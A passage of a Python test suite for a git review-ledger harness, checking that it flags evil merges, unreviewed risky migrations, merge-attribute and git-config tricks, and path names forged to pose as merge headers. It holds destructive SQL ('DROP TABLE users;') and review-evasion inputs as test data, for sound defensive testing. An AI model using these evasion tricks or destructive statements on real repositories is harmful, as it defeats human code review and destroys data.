                     "origin/main", when=repo.next_date())
            cur = (repo.path / path_of(sid)).read_text()
            repo.commit(f"feat: {sid}\n\nDone.\n\nStory: {sid}",
                        {path_of(sid): cur + "\n## Breaker rounds\n" + round_line(1, head)})
            pr = []
            if not land:
                repo.git("push", "-q", "origin", branch)
                repo.git("checkout", "-q", "main")
                pr = self.codes(self.check(tb.BreakerPullRequestTest.pull_request(self, repo, branch, number=number),
                                           "--ci", env=PR_ENV)[1])
            repo.git("checkout", "-q", "main")
            repo.git("merge", "-q", "--no-ff", "-m", f"Merge {branch}\n\nPart-of: {sid}", branch,
                     when=repo.next_date())
            repo.publish()
            return pr

        build("AUTH-002", "y", edit if story_renames else rename, True)
        pr = build("AUTH-001", "x", rename if story_renames else edit, False)
        keep = ("BREAKER", "RISKY_AFTER")
        return ([c for c in pr if c.startswith(keep)],
                [c for c in self.codes(self.check(repo)[1]) if c.startswith(keep)])

    def test_HARN_022_S1_breaker12_a_sync_merge_across_a_risky_rename_is_stale_accepted_fail_closed(self):
        cases = {"main renames": (False, False, 211), "main renames and edits": (False, True, 212),
                 "the story renames": (True, False, 213)}
        for name, (story_renames, edit_too, number) in cases.items():
            with self.subTest(case=name):
                pr, trunk = self.rename_sync(story_renames, edit_too, number)
                self.assertIn("BREAKER_STALE", pr)
                self.assertIn("BREAKER_STALE", trunk)


class HarnRound13Test(BreakerCase):
    """HARN-022 cold breaker, round 13 (ESC-391, ESC-392): from the round's probes. Git output that carries path names
    is read by position, never searched for text: a path cannot pose as another merge's header. An id with no story
    file never counts as an open story."""

    codes = HarnRound7Test.codes

    def header_collision(self, attack: bool, pull_request: bool, number: int) -> list[str]:
        """A merge whose own resolution adds a hunk to a risky file present at the base and in both parents, named
        after another listed merge's diff-tree header (`attack`), or plainly. The trunk's codes, or the pull
        request's when `pull_request`."""
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"h{self.repos}")
        repo.commit("docs: plan\n\nNo-story: docs",
                    {path_of("AUTH-001"): story("AUTH-001", touches=("db/migrations/x.sql",)),
                     path_of("AUTH-003"): story("AUTH-003", touches=("db/migrations/q.sql",))})
        if not pull_request:  # the other merge: an old one on the trunk
            repo.git("checkout", "-q", "-b", "old")
            repo.commit("docs: old migration\n\nNo-story: docs", {"db/migrations/0001.sql": "create table a();\n"})
            repo.git("checkout", "-q", "main")
            repo.commit("docs: main moves\n\nNo-story: docs")
            other = repo.merge("old", "Merge old\n\nNo-story: docs")
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: RISKY_TOML})
        repo.publish()
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        if pull_request:  # the other merge: inside the pull request, on a branch that forked before the file
            early = repo.sha()
            repo.git("checkout", "-q", "-b", "e", early)
            repo.commit("feat: q\n\nPart-of: AUTH-003", {"db/migrations/q.sql": "create table q();\n"})
            repo.git("checkout", "-q", "-b", "d", early)
            repo.commit("feat: d\n\nPart-of: AUTH-003")
            other = repo.merge("e", "Merge e\n\nPart-of: AUTH-003")
            repo.git("checkout", "-q", "main")
        auto = repo.git("merge-tree", "--write-tree", f"{other}^1", f"{other}^2").split()[0]
        tree = repo.git("rev-parse", f"{other}^{{tree}}").strip()
        name = f"{auto} {tree}\ndb/migrations/p.sql" if attack else "db/migrations/p.sql"
        body = "".join(f"line {i}\n" for i in range(40))
        head = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001", {name: body})
        cur = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): cur + "\n## Breaker rounds\n" + round_line(1, head)})
        repo.publish()
        if pull_request:
            repo.git("checkout", "-q", "-b", "b")
            repo.merge("d", "Merge d\n\nPart-of: AUTH-003")
        repo.git("checkout", "-q", "-b", "c")
        repo.commit("docs: c\n\nNo-story: docs")
        repo.git("checkout", "-q", "b" if pull_request else "main")
        repo.commit("docs: b\n\nNo-story: docs")
        repo.git("merge", "-q", "--no-ff", "--no-commit", "c")
        (repo.path / name).write_text(body.replace("line 20\n", "line 20\nDROP TABLE users;\n"))
        repo.git("add", "-A")
        repo.git("commit", "-q", "-m", "Merge c\n\nNo-story: docs", when=repo.next_date())
        if not pull_request:
            repo.publish()
            return self.codes(self.check(repo)[1])
        repo.git("push", "-q", "origin", "b")
        repo.git("checkout", "-q", "main")
        return self.codes(self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "b", number=number), "--ci",
                                     env=PR_ENV)[1])

    def test_HARN_022_S3_breaker13_a_path_named_like_another_merges_header_never_hides_an_evil_merge_ESC_391(self):
        for pull_request, number in ((False, 0), (True, 231)):
            for attack in (False, True):
                with self.subTest(pull_request=pull_request, attack=attack):
                    self.assertIn("RISKY_NO_STORY", self.header_collision(attack, pull_request, number + attack))

    def test_HARN_022_S3_breaker13_an_id_with_no_story_file_never_counts_as_an_open_story_ESC_392(self):
        migration = "db/migrations/0001.sql"
        expected = {"Part-of: AUTH-001": "RISKY_AFTER_CLOSE", "Part-of: AUTH-001, ZZZ-999": "RISKY_AFTER_CLOSE",
                    "Part-of: ZZZ-999": "RISKY_NO_STORY"}
        for enforce in ("block", "warn"):
            for trailer, code in expected.items():
                with self.subTest(enforce=enforce, trailer=trailer):
                    self.repos = getattr(self, "repos", 0) + 1
                    repo = GitRepo(self.tmp, name=f"u{self.repos}")
                    repo.commit("docs: plan\n\nNo-story: docs",
                                {path_of("AUTH-001"): story("AUTH-001", touches=(migration,))})
                    since = repo.commit("chore: adopt\n\nNo-story: harness")
                    harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: RISKY_TOML})
                    repo.state(f'[ledger]\nsince = "{since}"\nenforce = "{enforce}"\n')
                    head = repo.commit("feat: work\n\nPart-of: AUTH-001", {migration: "create table a();\n"})
                    cur = (repo.path / path_of("AUTH-001")).read_text()
                    repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001",
                                {path_of("AUTH-001"): cur + "\n## Breaker rounds\n" + round_line(1, head)})
                    repo.commit(f"fix: unreviewed migration change\n\n{trailer}", {migration: "drop table users;\n"})
                    repo.publish()
                    rc, diffs = self.check(repo)
                    self.assertIn(code, [d["code"] for d in diffs if d["level"] == "error"])
                    self.assertNotEqual(rc, 0)


class HarnRound14Test(BreakerCase):
    """HARN-022 cold breaker, round 14 (ESC-393): from the round's probes. A pull request knows the story ids its head
    has, what the trunk holds after the merge, never the union with the trunk's; the control-character fallback counts
    a conflicted path only when it is risky."""

    codes = HarnRound7Test.codes
    MIGRATION = "db/migrations/0001.sql"

    def deleting_pull_request(self, enforce: str, closed: bool, number: int) -> tuple[list[str], list[str]]:
        """A pull request that deletes AUTH-002's story file: with a risky change under `Part-of: AUTH-002` when the
        story is open, or, when `closed`, after AUTH-002 closed, touching nothing risky. The pull request's error
        codes and the trunk's after it lands."""
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"d{self.repos}")
        repo.commit("docs: plan\n\nNo-story: docs", {path_of("AUTH-001"): story("AUTH-001"),
                                                     path_of("AUTH-002"): story("AUTH-002", touches=(self.MIGRATION,))})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: RISKY_TOML})
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "{enforce}"\n')
        if closed:
            head = repo.commit("feat: two\n\nPart-of: AUTH-002", {self.MIGRATION: "create table b();\n"})
            cur = (repo.path / path_of("AUTH-002")).read_text()
            repo.commit("feat: AUTH-002\n\nDone.\n\nStory: AUTH-002",
                        {path_of("AUTH-002"): cur + "\n## Breaker rounds\n" + round_line(1, head)})
        repo.publish()
        repo.git("checkout", "-q", "-b", "feature")
        repo.git("rm", "-q", path_of("AUTH-002"))
        if closed:
            repo.commit("docs: archive AUTH-002\n\nNo-story: docs", {"docs/archive.md": "AUTH-002\n"})
        else:
            repo.commit("feat: unreviewed migration\n\nPart-of: AUTH-002", {self.MIGRATION: "drop table users;\n"})
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        pr = [d["code"] for d in self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "feature", number=number),
                                            "--ci", env=PR_ENV)[1] if d["level"] == "error"]
        repo.merge("feature", "Merge pull request\n\nNo-story: docs" if closed else
                   "Merge pull request\n\nPart-of: AUTH-002")
        repo.publish()
        return pr, [d["code"] for d in self.check(repo)[1] if d["level"] == "error"]

    def test_HARN_022_S3_breaker14_a_pull_request_that_deletes_a_story_file_knows_no_such_story_ESC_393(self):
        for enforce, number in (("block", 241), ("warn", 242)):
            with self.subTest(enforce=enforce):
                pr, trunk = self.deleting_pull_request(enforce, False, number)
                self.assertIn("RISKY_NO_STORY", pr)
                self.assertIn("RISKY_NO_STORY", trunk)

    def test_HARN_022_S1_breaker14_deleting_a_closed_storys_file_with_nothing_risky_gets_no_risky_error_ESC_393(self):
        """A closed story's id stays known when its file goes (ESC-400): no RISKY_* for its earlier commits. The
        pull request reads as the trunk will once it lands; the BREAKER_MISSING a closed story without its file gets is
        older than HARN-022 and the trunk's too."""
        pr, trunk = self.deleting_pull_request("block", True, 243)
        self.assertFalse([c for c in pr if c.startswith("RISKY")], pr)
        breaker = lambda codes: [c for c in codes if c.startswith(("RISKY", "BREAKER"))]  # noqa: E731
        self.assertEqual(breaker(pr), breaker(trunk))  # UNKNOWN_STORY is attribution's, on the trunk's commits

    def conflict_flow(self, notes: str, number: int) -> tuple[list[str], list[str]]:
        """build-story's flow: a round on the head, `git merge origin/main` with a hand-resolved conflict on the
        non-risky `notes` while main changed a risky file under another closed story, then Story:. The BREAKER_ and
        RISKY_ codes of the pull request and of the trunk."""
        m1, m2 = "db/migrations/0001.sql", "db/migrations/0002.sql"
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"c{self.repos}")
        repo.commit("docs: plan\n\nNo-story: docs", {path_of("AUTH-001"): story("AUTH-001", touches=(m1,)),
                                                     path_of("AUTH-002"): story("AUTH-002", touches=(m2,)),
                                                     notes: "base\n"})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: RISKY_TOML})
        repo.state(f'[ledger]\nsince = "{since}"\n')
        repo.publish()
        repo.git("checkout", "-q", "-b", "feature")
        head = repo.commit("feat: work\n\nPart-of: AUTH-001", {m1: "create table a();\n", notes: "feature\n"})
        repo.git("checkout", "-q", "main")
        h2 = repo.commit("feat: two\n\nPart-of: AUTH-002", {m2: "create table b();\n"})
        cur = (repo.path / path_of("AUTH-002")).read_text()
        repo.commit("feat: AUTH-002\n\nDone.\n\nStory: AUTH-002",
                    {path_of("AUTH-002"): cur + "\n## Breaker rounds\n" + round_line(1, h2)})
        repo.commit("docs: notes\n\nNo-story: docs", {notes: "main\n"})
        repo.publish()
        repo.git("checkout", "-q", "feature")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge origin/main\n\nPart-of: AUTH-001", "origin/main",
                 check=False, when=repo.next_date())
        repo.write(notes, "feature and main\n")
        repo.git("add", "-A")
        repo.git("commit", "-q", "--no-edit", when=repo.next_date())
        cur = (repo.path / path_of("AUTH-001")).read_text()
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): cur + "\n## Breaker rounds\n" + round_line(1, head)})
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        keep = ("BREAKER", "RISKY")
        pr = [c for c in self.codes(self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "feature",
                                                                                   number=number), "--ci",
                                               env=PR_ENV)[1]) if c.startswith(keep)]
        repo.merge("feature", "Merge pull request\n\nPart-of: AUTH-001")
        repo.publish()
        return pr, [c for c in self.codes(self.check(repo)[1]) if c.startswith(keep)]

    def test_HARN_022_S1_breaker14_a_control_character_in_a_non_risky_conflicted_path_is_no_own_change_ESC_393(self):
        for notes, number in (("docs/notes.txt", 244), ("docs/notes\tdraft.txt", 245), ("docs/notes\ndraft.txt", 246)):
            with self.subTest(notes=notes):
                self.assertEqual(self.conflict_flow(notes, number), ([], []))


class HarnRound15Test(BreakerCase):
    """HARN-022 cold breaker, round 15 (ESC-394, ESC-395): from the round's probes. git's merge is read with no
    attributes (an empty attribute source, no attributes file; a non-empty `$GIT_DIR/info/attributes` fails closed),
    `.gitattributes` at any depth is always risky, and whether a path is risky is git's pathspec's call, never a regex
    of the ledger's."""

    codes = HarnRound7Test.codes
    TOOL = HarnRound11Test.TOOL
    MIG = "db/migrations/0001.sql"
    BASE = "".join(f"l{i}\n" for i in range(1, 11)).replace("l5\n", "GRANT ALL;\n")

    def grant_flow(self, attrs: bool, conflict: bool, number: int) -> tuple[GitRepo, list[str]]:
        """build-story's flow on a migration: AUTH-001's branch rewrites a GRANT; main lands AUTH-002's reviewed
        fix of the same line (`conflict`) or of another line; the sync merge takes the union of both (by git when a
        `merge=union` attribute was committed, `attrs`, else by hand). The trunk repo after landing and the pull
        request's codes."""
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"g{self.repos}")
        st = {s: story(s, touches=(self.MIG,)) for s in ("AUTH-001", "AUTH-002")}
        repo.commit("docs: plan\n\nNo-story: docs", {**{path_of(s): x for s, x in st.items()}, self.MIG: self.BASE})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: RISKY_TOML})
        if attrs:
            repo.commit("docs: line endings\n\nNo-story: docs", {".gitattributes": "**/migrations/** merge=union\n"})
        repo.publish()
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        repo.git("checkout", "-q", "-b", "feature")
        head = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001",
                           {self.MIG: self.BASE.replace("GRANT ALL;\n", "GRANT ALL; -- audited\n")})
        repo.git("checkout", "-q", "main")
        fixed = self.BASE.replace("GRANT ALL;\n", "GRANT SELECT;\n") if conflict else \
            self.BASE.replace("l9\n", "l9 fixed\n")
        h2 = repo.commit("feat: AUTH-002 fix\n\nPart-of: AUTH-002", {self.MIG: fixed})
        repo.commit("feat: AUTH-002\n\nDone.\n\nStory: AUTH-002",
                    {path_of("AUTH-002"): st["AUTH-002"] + "\n## Breaker rounds\n" + round_line(1, h2)})
        repo.publish()
        repo.git("checkout", "-q", "feature")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge origin/main\n\nPart-of: AUTH-001", "origin/main",
                 check=False, when=repo.next_date())
        if conflict and not attrs:  # by hand, to the very text the union gives
            repo.write(self.MIG, self.BASE.replace("GRANT ALL;\n", "GRANT ALL; -- audited\nGRANT SELECT;\n"))
            repo.git("add", "-A")
            repo.git("commit", "-q", "--no-edit", when=repo.next_date())
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): st["AUTH-001"] + "\n## Breaker rounds\n" + round_line(1, head)})
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        pr = self.codes(self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "feature", number=number), "--ci",
                                   env=PR_ENV)[1])
        repo.merge("feature", "Merge pull request\n\nPart-of: AUTH-001")
        repo.publish()
        return repo, pr

    def test_HARN_022_S3_breaker15_a_merge_union_attribute_never_hides_a_merges_own_change_ESC_394(self):
        for attrs, number in ((False, 251), (True, 252)):
            with self.subTest(attrs=attrs):
                repo, pr = self.grant_flow(attrs, True, number)
                self.assertIn("GRANT SELECT;", (repo.path / self.MIG).read_text())
                self.assertIn("BREAKER_STALE", pr)
                self.assertIn("BREAKER_STALE", self.codes(self.check(repo)[1]))

    def test_HARN_022_S3_breaker15_an_attributes_file_added_later_or_left_in_the_work_tree_clears_nothing_ESC_394(self):
        repo, _ = self.grant_flow(False, True, 253)
        self.assertIn("BREAKER_STALE", self.codes(self.check(repo)[1]))
        repo.write(".gitattributes", "**/migrations/** merge=union\n")
        self.assertIn("BREAKER_STALE", self.codes(self.check(repo)[1]))
        repo.commit("docs: attributes\n\nNo-story: docs")
        repo.publish()
        codes = self.codes(self.check(repo)[1])
        self.assertIn("BREAKER_STALE", codes)
        self.assertIn("RISKY_NO_STORY", codes)

    def test_HARN_022_S3_breaker15_an_attributes_file_at_any_depth_is_always_risky_ESC_394(self):
        for name in (".gitattributes", "apps/api/.gitattributes"):
            with self.subTest(path=name):
                self.repos = getattr(self, "repos", 0) + 1
                repo = GitRepo(self.tmp, name=f"a{self.repos}")
                repo.commit("docs: plan\n\nNo-story: docs", {path_of("AUTH-001"): story("AUTH-001")})
                since = repo.commit("chore: adopt\n\nNo-story: harness")
                harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: RISKY_TOML})
                repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
                repo.commit("docs: attributes\n\nNo-story: docs", {name: "* text=auto\n"})
                repo.publish()
                self.assertIn("RISKY_NO_STORY", self.codes(self.check(repo)[1]))

    def test_HARN_022_S1_breaker15_a_local_info_attributes_file_fails_closed_and_says_so_ESC_394(self):
        repo, pr = self.grant_flow(False, False, 254)
        self.assertNotIn("BREAKER_STALE", pr)
        self.assertNotIn("BREAKER_STALE", self.codes(self.check(repo)[1]))
        info = repo.path / ".git" / "info"
        info.mkdir(exist_ok=True)
        (info / "attributes").write_text("* -diff\n")
        rc, diffs = self.check(repo)
        self.assertIn("BREAKER_STALE", [d["code"] for d in diffs])
        self.assertIn("MERGE_ATTRIBUTES", [d["code"] for d in diffs])

    def test_HARN_022_S1_breaker15_a_union_attribute_sync_merge_is_stale_accepted_fail_closed(self):
        """A repository that merges a risky file with `merge=union` gets BREAKER_STALE on a sync merge git merged by
        that attribute: attributes no longer steer the ledger's merge (ESC-394), accepted as fail-closed
        (coordinator, 2026-11-28). The remedy is a breaker round on the sync merge, or a Decision."""
        lines = HarnRound11Test.LINES
        codes = HarnRound11Test.sync_flow(self, lines, lines.replace(b"line 30\n", b"line 30\nX added\n"),
                                          lines.replace(b"line 30\n", b"line 30\nY added\n"), False,
                                          ".keelokit/bin/tool.py merge=union\n")
        self.assertIn("BREAKER_STALE", codes)

    def binary_flow(self, pattern: str, number: int) -> tuple[list[str], list[str]]:
        """A sync merge that resolves a binary conflict on a risky file by keeping the branch's bytes, dropping main's
        reviewed fix, with the risky pattern spelled `pattern`. The pull request's codes and the trunk's."""
        target = "infra/blob.bin"
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"b{self.repos}")
        st = {s: story(s, touches=("apps/web/page.ts",)) for s in ("AUTH-001", "AUTH-002")}

        def put(data: bytes) -> None:
            (repo.path / "infra").mkdir(exist_ok=True)
            (repo.path / target).write_bytes(data)

        put(b"\x00base\x00" * 10)
        repo.commit("docs: plan\n\nNo-story: docs", {path_of(s): x for s, x in st.items()})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: f'rounds = 3\npaths = ["{pattern}"]\n'})
        repo.publish()
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        repo.git("checkout", "-q", "-b", "feature")
        put(b"\x00feature\x00" * 10)
        head = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001")
        repo.git("checkout", "-q", "main")
        put(b"\x00REVIEWED-FIX\x00" * 10)
        h2 = repo.commit("feat: AUTH-002 fix\n\nPart-of: AUTH-002")
        repo.commit("feat: AUTH-002\n\nDone.\n\nStory: AUTH-002",
                    {path_of("AUTH-002"): st["AUTH-002"] + "\n## Breaker rounds\n" + round_line(1, h2)})
        repo.publish()
        repo.git("checkout", "-q", "feature")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge origin/main\n\nPart-of: AUTH-001", "origin/main",
                 check=False, when=repo.next_date())
        repo.git("checkout", "--ours", "--", target)
        repo.git("add", target)
        repo.git("commit", "-q", "--no-edit", when=repo.next_date())
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): st["AUTH-001"] + "\n## Breaker rounds\n" + round_line(1, head)})
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        pr = self.codes(self.check(tb.BreakerPullRequestTest.pull_request(self, repo, "feature", number=number), "--ci",
                                   env=PR_ENV)[1])
        repo.merge("feature", "Merge pull request\n\nPart-of: AUTH-001")
        repo.publish()
        return pr, self.codes(self.check(repo)[1])

    def test_HARN_022_S3_breaker15_a_risky_conflict_is_classified_by_gits_pathspec_ESC_395(self):
        for pattern, number in (("infra/**", 255), ("infra", 256), ("infra/", 257), ("infra/[a-z]*.bin", 258)):
            with self.subTest(pattern=pattern):
                pr, trunk = self.binary_flow(pattern, number)
                self.assertIn("BREAKER_STALE", pr)
                self.assertIn("BREAKER_STALE", trunk)

    def test_HARN_022_S3_breaker15_a_no_story_change_under_each_pattern_spelling_is_risky_ESC_395(self):
        for pattern in ("infra", "infra/", "infra/[a-z]*.bin"):
            with self.subTest(pattern=pattern):
                self.repos = getattr(self, "repos", 0) + 1
                repo = GitRepo(self.tmp, name=f"n{self.repos}")
                repo.commit("docs: plan\n\nNo-story: docs", {path_of("AUTH-001"): story("AUTH-001")})
                since = repo.commit("chore: adopt\n\nNo-story: harness")
                harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: f'rounds = 3\npaths = ["{pattern}"]\n'})
                repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
                (repo.path / "infra").mkdir(exist_ok=True)
                (repo.path / "infra/blob.bin").write_bytes(b"\x00x\x00")
                repo.commit("chore: sneak\n\nNo-story: docs")
                repo.publish()
                self.assertIn("RISKY_NO_STORY", self.codes(self.check(repo)[1]))


class HarnRound16Test(BreakerCase):
    """HARN-022 cold breaker, round 16 (ESC-396): from the round's probes. Every git read the ledger makes runs in one
    hermetic environment: no system or global config, no config from the environment, no system attributes, no
    pathspec switches; explicit flags and pins beat config; repository-local merge or diff drivers fail closed."""

    codes = HarnRound7Test.codes
    MIG = HarnRound15Test.MIG
    BASE = HarnRound15Test.BASE

    def ours_flow(self, number: int) -> tuple[GitRepo, GitRepo]:
        """build-story's sync merge keeping the branch's version of a migration, dropping main's reviewed fix (the
        merge's own change). The trunk repo after landing and the pull request's clone."""
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"o{self.repos}")
        st = {s: story(s, touches=(self.MIG,)) for s in ("AUTH-001", "AUTH-002")}
        repo.commit("docs: plan\n\nNo-story: docs", {**{path_of(s): x for s, x in st.items()}, self.MIG: self.BASE})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: RISKY_TOML})
        repo.publish()
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        repo.git("checkout", "-q", "-b", "feature")
        head = repo.commit("feat: AUTH-001 work\n\nPart-of: AUTH-001",
                           {self.MIG: self.BASE.replace("GRANT ALL;\n", "GRANT ALL; -- audited\n")})
        repo.git("checkout", "-q", "main")
        h2 = repo.commit("feat: AUTH-002 fix\n\nPart-of: AUTH-002",
                         {self.MIG: self.BASE.replace("GRANT ALL;\n", "GRANT SELECT;\n")})
        repo.commit("feat: AUTH-002\n\nDone.\n\nStory: AUTH-002",
                    {path_of("AUTH-002"): st["AUTH-002"] + "\n## Breaker rounds\n" + round_line(1, h2)})
        repo.publish()
        repo.git("checkout", "-q", "feature")
        repo.git("merge", "-q", "--no-ff", "-m", "Merge origin/main\n\nPart-of: AUTH-001", "origin/main",
                 check=False, when=repo.next_date())
        repo.git("checkout", "--ours", self.MIG)
        repo.git("add", "-A")
        repo.git("commit", "-q", "--no-edit", when=repo.next_date())
        repo.commit("feat: AUTH-001\n\nDone.\n\nStory: AUTH-001",
                    {path_of("AUTH-001"): st["AUTH-001"] + "\n## Breaker rounds\n" + round_line(1, head)})
        repo.git("push", "-q", "origin", "feature")
        repo.git("checkout", "-q", "main")
        pr = tb.BreakerPullRequestTest.pull_request(self, repo, "feature", number=number)
        repo.merge("feature", "Merge pull request\n\nPart-of: AUTH-001")
        repo.publish()
        return repo, pr

    def config_sources(self, key: str, value: str) -> dict:
        """name -> the environment that sets `key` from that outside source (a global file, a system file, the
        environment's GIT_CONFIG_COUNT or GIT_CONFIG_PARAMETERS)."""
        self.repos = getattr(self, "repos", 0) + 1
        section, name = key.rsplit(".", 1)
        conf = self.tmp / f"conf{self.repos}"
        conf.write_text(f"[{section}]\n\t{name} = {value}\n")
        return {"global file": {"GIT_CONFIG_GLOBAL": str(conf)},
                "system file": {"GIT_CONFIG_NOSYSTEM": "0", "GIT_CONFIG_SYSTEM": str(conf)},
                "GIT_CONFIG_COUNT": {"GIT_CONFIG_COUNT": "1", "GIT_CONFIG_KEY_0": key, "GIT_CONFIG_VALUE_0": value},
                "GIT_CONFIG_PARAMETERS": {"GIT_CONFIG_PARAMETERS": f"'{key}={value}'"}}

    def test_HARN_022_S3_breaker16_outside_config_never_hides_a_merges_own_change_ESC_396(self):
        repo, pr = self.ours_flow(261)
        self.assertIn("BREAKER_STALE", self.codes(self.check(pr, "--ci", env=PR_ENV)[1]))
        self.assertIn("BREAKER_STALE", self.codes(self.check(repo)[1]))
        for key, value in (("log.diffMerges", "first-parent"), ("log.diffMerges", "combined"),
                           ("merge.default", "union")):
            for source, env in self.config_sources(key, value).items():
                with self.subTest(key=key, value=value, source=source):
                    self.assertIn("BREAKER_STALE", self.codes(self.check(pr, "--ci", env={**PR_ENV, **env})[1]))
                    self.assertIn("BREAKER_STALE", self.codes(self.check(repo, env=env)[1]))

    def test_HARN_022_S3_breaker16_repository_config_pins_or_fails_closed_ESC_396(self):
        repo, pr = self.ours_flow(262)
        for clone in (repo, pr):
            clone.git("config", "log.diffMerges", "first-parent")
            args, env = (("--ci",), PR_ENV) if clone is pr else ((), None)
            with self.subTest(clone="pull request" if clone is pr else "trunk", key="log.diffMerges"):
                self.assertIn("BREAKER_STALE", self.codes(self.check(clone, *args, env=env)[1]))
            clone.git("config", "merge.default", "union")
            with self.subTest(clone="pull request" if clone is pr else "trunk", key="merge.default"):
                codes = [d["code"] for d in self.check(clone, *args, env=env)[1]]  # MERGE_CONFIG is a warning
                self.assertIn("BREAKER_STALE", codes)
                self.assertIn("MERGE_CONFIG", codes)

    def test_HARN_022_S1_breaker16_a_local_driver_config_says_so_on_a_clean_flow_ESC_396(self):
        repo, _ = HarnRound15Test.grant_flow(self, False, False, 263)
        self.assertNotIn("BREAKER_STALE", self.codes(self.check(repo)[1]))
        repo.git("config", "merge.ours.driver", "true")
        codes = [d["code"] for d in self.check(repo)[1]]  # MERGE_CONFIG is a warning
        self.assertIn("MERGE_CONFIG", codes)
        self.assertIn("BREAKER_STALE", codes)

    def test_HARN_022_S3_breaker16_pathspec_switches_in_the_environment_change_nothing_ESC_396(self):
        self.repos = getattr(self, "repos", 0) + 1
        repo = GitRepo(self.tmp, name=f"p{self.repos}")
        repo.commit("docs: plan\n\nNo-story: docs", {path_of("AUTH-001"): story("AUTH-001"),
                                                     self.MIG: "create table a();\n"})
        since = repo.commit("chore: adopt\n\nNo-story: harness")
        harness(repo, "chore: risky\n\nNo-story: harness", {RISKY: RISKY_TOML})
        repo.state(f'[ledger]\nsince = "{since}"\nenforce = "block"\n')
        repo.commit("docs: tweak\n\nNo-story: docs", {self.MIG: "drop table users;\n"})
        repo.publish()
        for var in ("GIT_LITERAL_PATHSPECS", "GIT_GLOB_PATHSPECS", "GIT_NOGLOB_PATHSPECS", "GIT_ICASE_PATHSPECS"):
            with self.subTest(env=var):
                self.assertIn("RISKY_NO_STORY", self.codes(self.check(repo, env={var: "1"})[1]))

    def test_HARN_022_S3_breaker16_every_git_read_runs_hermetic_ESC_396(self):
        """The system attributes file cannot be moved in a test: the environment every git read gets is checked."""
        import importlib.util
        import sys
        spec = importlib.util.spec_from_file_location("keelokit_ledger_hermetic", LEDGER)
        module = importlib.util.module_from_spec(spec)
        argv, sys.argv = sys.argv, ["ledger.py"]
        try:
            spec.loader.exec_module(module)
        finally:
            sys.argv = argv
        dirty = {"GIT_CONFIG_PARAMETERS": "'merge.default=union'", "GIT_CONFIG_COUNT": "1",
                 "GIT_CONFIG_KEY_0": "merge.default", "GIT_CONFIG_VALUE_0": "union", "GIT_CONFIG_SYSTEM": "/tmp/x",
                 "GIT_CONFIG_GLOBAL": "/tmp/y", "GIT_LITERAL_PATHSPECS": "1", "GIT_ATTR_SOURCE": "HEAD"}
        saved = {k: os.environ.get(k) for k in dirty}
        os.environ.update(dirty)
        try:
            env = module.hermetic_env()
        finally:
            for k, v in saved.items():
                os.environ.pop(k, None) if v is None else os.environ.__setitem__(k, v)
        self.assertEqual((env.get("GIT_CONFIG_NOSYSTEM"), env.get("GIT_CONFIG_GLOBAL"), env.get("GIT_ATTR_NOSYSTEM")),
                         ("1", os.devnull, "1"))
        for k in ("GIT_CONFIG_PARAMETERS", "GIT_CONFIG_SYSTEM", "GIT_LITERAL_PATHSPECS", "GIT_ATTR_SOURCE"):
            self.assertNotIn(k, env)
        pins = {env[f"GIT_CONFIG_KEY_{i}"]: env[f"GIT_CONFIG_VALUE_{i}"] for i in range(int(env["GIT_CONFIG_COUNT"]))}
        self.assertEqual({k: pins.get(k) for k in ("log.diffMerges", "merge.renormalize", "core.autocrlf",
                                                   "trailer.separators")},
                         {"log.diffMerges": "separate", "merge.renormalize": "false", "core.autocrlf": "false",
                          "trailer.separators": ":"})
        self.assertNotIn("merge.default", pins)  # a pinned name a user driver could shadow (ESC-397)
